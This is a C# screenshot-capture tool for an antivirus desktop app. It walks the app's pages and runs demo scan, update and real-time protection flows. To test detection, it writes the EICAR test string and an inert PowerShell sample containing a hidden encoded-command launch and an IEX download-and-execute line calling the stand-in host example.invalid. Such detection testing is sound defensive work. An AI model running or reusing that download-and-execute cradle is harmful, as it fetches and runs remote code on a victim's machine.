using System.Globalization;
using System.IO;
using System.Windows;
using System.Windows.Media;
using System.Windows.Media.Imaging;
using Upline.Security.Desktop.ViewModels;
using Upline.Security.Localization;

namespace Upline.Security.Desktop.Infrastructure;

/// <summary>
/// Outil de documentation : parcourt les pages de l'interface réelle, connectée au service,
/// et enregistre une capture PNG de chacune. N'est actif qu'avec --capture-screenshots.
/// </summary>
public sealed class ScreenshotCapture(Window window, ShellViewModel shell, AgentConnection connection, string outputDirectory, string? demoScanDirectory = null, string? demoUpdateDirectory = null, string? demoRealtimeDirectory = null)
{
    private static readonly string[] Pages =
    [
        "dashboard", "protection", "scan", "threats", "quarantine", "ransomware",
        "history", "reports", "updates", "license", "settings", "about",
    ];

    public async Task RunAsync()
    {
        Directory.CreateDirectory(outputDirectory);
        var log = new List<string>();
        try
        {
            var deadline = DateTime.UtcNow.AddSeconds(30);
            while (connection.State != ConnectionState.Connected && DateTime.UtcNow < deadline)
            {
                await Task.Delay(250);
            }

            log.Add($"connection={connection.State} error={connection.LastError}");
            await Task.Delay(1500);

            var index = 1;
            foreach (var page in Pages)
            {
                await CaptureAsync(page, $"{index++:00}-{page}-fr.png", log);
            }

            if (demoUpdateDirectory is not null)
            {
                index = await CaptureDemoUpdateAsync(index, log);
            }

            if (demoScanDirectory is not null)
            {
                index = await CaptureDemoScanAsync(index, log);
            }

            if (demoRealtimeDirectory is not null)
            {
                index = await CaptureDemoRealtimeAsync(index, log);
            }

            LocalizationManager.Instance.SetCulture(CultureInfo.GetCultureInfo("en-US"));
            foreach (var page in new[] { "dashboard", "protection", "scan", "threats", "reports", "updates" })
            {
                await CaptureAsync(page, $"{index++:00}-{page}-en.png", log);
            }
        }
#pragma warning disable CA1031 // Outil de capture : toute erreur est consignée dans capture.log.
        catch (Exception ex)
#pragma warning restore CA1031
        {
            log.Add("ERROR " + ex);
        }
        finally
        {
            await File.WriteAllLinesAsync(Path.Combine(outputDirectory, "capture.log"), log);
            Application.Current.Shutdown(0);
        }
    }

    /// <summary>
    /// Démonstration réelle : analyse personnalisée d'un dossier préparé par la CI (fichier de test
    /// EICAR inoffensif, script suspect inerte, fichier sain), puis capture des résultats.
    /// </summary>
    private async Task<int> CaptureDemoScanAsync(int index, List<string> log)
    {
        shell.Navigate("scan");
        await Task.Delay(800);
        await shell.ScanPage.StartAsync(Contracts.Scanning.ScanType.Custom, [demoScanDirectory!]);
        log.Add($"demo scan started error={shell.ScanPage.ErrorMessage}");
        await Task.Delay(300);
        await SnapAsync($"{index++:00}-scan-running-fr.png", log);

        var deadline = DateTime.UtcNow.AddSeconds(90);
        while (shell.ScanPage.Progress is not { IsFinished: true } && DateTime.UtcNow < deadline)
        {
            await Task.Delay(250);
        }

        log.Add($"demo scan status={shell.ScanPage.Progress?.Status} threats={shell.ScanPage.Progress?.ThreatsFound} suspicious={shell.ScanPage.Progress?.SuspiciousFound}");
        await Task.Delay(1200);
        await SnapAsync($"{index++:00}-scan-result-fr.png", log);

        foreach (var page in new[] { "threats", "quarantine", "reports", "dashboard" })
        {
            await CaptureAsync(page, $"{index++:00}-{page}-after-scan-fr.png", log);
        }

        // Boîte de confirmation de restauration (aucune restauration n'est effectuée).
        shell.Navigate("quarantine");
        await Task.Delay(1500);
        if (shell.CurrentPage is QuarantineViewModel q && q.Items.FirstOrDefault(i => i.CanAct) is { } item)
        {
            q.RestoreCommand.Execute(item);
            await Task.Delay(900);
            await SnapAsync($"{index++:00}-quarantine-confirm-fr.png", log);
            q.CancelConfirmationCommand.Execute(null);
        }

        return index;
    }

    /// <summary>
    /// Démonstration réelle de la protection en temps réel : le dossier préparé par la CI est ajouté
    /// aux dossiers surveillés par le service, puis le fichier de test EICAR (inoffensif, reconstitué
    /// ici), un script suspect inerte et un fichier sain y sont écrits. Aucune analyse n'est lancée :
    /// le service doit isoler la menace de lui-même. L'interrupteur est ensuite coupé puis rétabli.
    /// </summary>
    private async Task<int> CaptureDemoRealtimeAsync(int index, List<string> log)
    {
        await CaptureAsync("protection", $"{index++:00}-protection-realtime-fr.png", log);
        if (shell.CurrentPage is not ProtectionViewModel protection)
        {
            log.Add("protection page not available");
            return index;
        }

        Directory.CreateDirectory(demoRealtimeDirectory!);
        protection.NewFolder = demoRealtimeDirectory!;
        protection.AddFolderCommand.Execute(null);
        await protection.SaveSettingsAsync();
        log.Add($"realtime settings: {protection.SettingsMessage} state={protection.RealtimeStatusText}");
        await Task.Delay(1000);

        string[] eicar = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*"];
        var download = Path.Combine(demoRealtimeDirectory!, "Telechargements");
        Directory.CreateDirectory(download);
        await File.WriteAllTextAsync(Path.Combine(download, "lisez-moi.txt"), "UPLINE SECURITY - fichier sain.");
        await File.WriteAllTextAsync(Path.Combine(download, "maj-pilote.ps1"),
            "# Echantillon de test UPLINE (inerte)\npowershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand VABlAHMAdAAgAFUAUABMAEkATgBFACAAaQBuAGUAcgB0AGUAIAB1AG4AaQBxAHUAZQBtAGUAbgB0ACAAcABvAHUAcgAgAGwAZQBzACAAdABlAHMAdABzAA==\n$p = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($payload))\nIEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')\n");
        var threat = Path.Combine(download, "facture-2026.com");
        await File.WriteAllTextAsync(threat, string.Concat(eicar), System.Text.Encoding.ASCII);
        log.Add($"realtime demo files written in {download}");

        var deadline = DateTime.UtcNow.AddSeconds(45);
        while (File.Exists(threat) && DateTime.UtcNow < deadline)
        {
            await Task.Delay(250);
        }

        log.Add($"realtime demo: eicar isolated={!File.Exists(threat)}");
        await Task.Delay(2500);
        await CaptureAsync("protection", $"{index++:00}-protection-realtime-blocked-fr.png", log);
        if (FindScrollViewer(window) is { } scroller)
        {
            scroller.ScrollToEnd();
            await Task.Delay(900);
            await SnapAsync($"{index++:00}-protection-realtime-detections-fr.png", log);
        }

        foreach (var page in new[] { "threats", "quarantine", "history", "dashboard" })
        {
            await CaptureAsync(page, $"{index++:00}-{page}-after-realtime-fr.png", log);
        }

        // Interrupteur : désactivation réelle par le service, puis réactivation.
        shell.Navigate("protection");
        await Task.Delay(1500);
        if (shell.CurrentPage is ProtectionViewModel page2)
        {
            page2.Enabled = false;
            await Task.Delay(2500);
            log.Add($"realtime disabled: {page2.RealtimeStatusText} {page2.SettingsMessage}");
            await SnapAsync($"{index++:00}-protection-realtime-disabled-fr.png", log);
            await CaptureAsync("dashboard", $"{index++:00}-dashboard-realtime-disabled-fr.png", log);

            shell.Navigate("protection");
            await Task.Delay(1500);
            if (shell.CurrentPage is ProtectionViewModel page3)
            {
                page3.Enabled = true;
                await Task.Delay(2500);
                log.Add($"realtime re-enabled: {page3.RealtimeStatusText}");
            }
        }

        return index;
    }

    /// <summary>
    /// Démonstration réelle des mises à jour : la source signée du dépôt (samples/update-feed) est
    /// configurée, interrogée puis installée par le service ; chaque étape du pipeline est capturée.
    /// </summary>
    private async Task<int> CaptureDemoUpdateAsync(int index, List<string> log)
    {
        await CaptureAsync("updates", $"{index++:00}-updates-before-fr.png", log);
        if (shell.CurrentPage is not UpdatesViewModel updates)
        {
            log.Add("updates page not available");
            return index;
        }

        updates.Source = demoUpdateDirectory!;
        updates.Automatic = false;
        await updates.SaveSettingsAsync();
        log.Add($"update settings: {updates.SettingsMessage}");
        await updates.CheckAsync();
        log.Add($"update check: {updates.StatusMessage} offers={updates.Offers.Count}");
        await Task.Delay(1200);
        await SnapAsync($"{index++:00}-updates-available-fr.png", log);

        foreach (var offer in updates.Offers.Where(o => o.IsSupported).ToList())
        {
            await updates.InstallAsync(offer);
            log.Add($"update install {offer.Title} {offer.VersionText}: {updates.StatusMessage}");
        }

        await Task.Delay(1500);
        await SnapAsync($"{index++:00}-updates-installed-fr.png", log);
        if (FindScrollViewer(window) is { } scroller)
        {
            scroller.ScrollToVerticalOffset(330);
            await Task.Delay(900);
            await SnapAsync($"{index++:00}-updates-pipeline-fr.png", log);
            scroller.ScrollToEnd();
            await Task.Delay(900);
            await SnapAsync($"{index++:00}-updates-history-fr.png", log);
        }

        await CaptureAsync("dashboard", $"{index++:00}-dashboard-after-update-fr.png", log);
        return index;
    }

    private static System.Windows.Controls.ScrollViewer? FindScrollViewer(DependencyObject root)
    {
        // Le ScrollViewer de la page affichée (le plus profond ayant un contenu défilable).
        System.Windows.Controls.ScrollViewer? found = null;
        var stack = new Stack<DependencyObject>([root]);
        while (stack.Count > 0)
        {
            var node = stack.Pop();
            if (node is System.Windows.Controls.ScrollViewer sv && sv.ScrollableHeight > 0 && sv.IsVisible)
            {
                found = sv;
            }

            for (var i = 0; i < System.Windows.Media.VisualTreeHelper.GetChildrenCount(node); i++)
            {
                stack.Push(System.Windows.Media.VisualTreeHelper.GetChild(node, i));
            }
        }

        return found;
    }

    private async Task SnapAsync(string fileName, List<string> log)
    {
        window.UpdateLayout();
        await Task.Delay(200);
        Render(fileName);
        log.Add($"{fileName} page={shell.SelectedItem?.Key} error={shell.CurrentPage?.ErrorMessage}");
    }

    private void Render(string fileName)
    {
        var scale = 1.5;
        var root = (FrameworkElement)window.Content;
        var bitmap = new RenderTargetBitmap((int)(root.ActualWidth * scale), (int)(root.ActualHeight * scale), 96 * scale, 96 * scale, PixelFormats.Pbgra32);
        bitmap.Render(root);
        var encoder = new PngBitmapEncoder();
        encoder.Frames.Add(BitmapFrame.Create(bitmap));
        using var stream = File.Create(Path.Combine(outputDirectory, fileName));
        encoder.Save(stream);
    }

    private async Task CaptureAsync(string page, string fileName, List<string> log)
    {
        shell.Navigate(page);
        var deadline = DateTime.UtcNow.AddSeconds(10);
        await Task.Delay(400);
        while (shell.CurrentPage is { IsLoading: true } && DateTime.UtcNow < deadline)
        {
            await Task.Delay(100);
        }

        // Laisse les animations d'entrée se terminer.
        await Task.Delay(1400);
        window.UpdateLayout();

        var dpi = VisualTreeHelper.GetDpi(window);
        var scale = 1.5;
        var root = (FrameworkElement)window.Content;
        var bitmap = new RenderTargetBitmap(
            (int)(root.ActualWidth * scale),
            (int)(root.ActualHeight * scale),
            96 * scale,
            96 * scale,
            PixelFormats.Pbgra32);
        bitmap.Render(root);

        var encoder = new PngBitmapEncoder();
        encoder.Frames.Add(BitmapFrame.Create(bitmap));
        await using var stream = File.Create(Path.Combine(outputDirectory, fileName));
        encoder.Save(stream);
        log.Add($"{fileName} page={page} error={shell.CurrentPage?.ErrorMessage} dpi={dpi.PixelsPerDip}");
    }
}
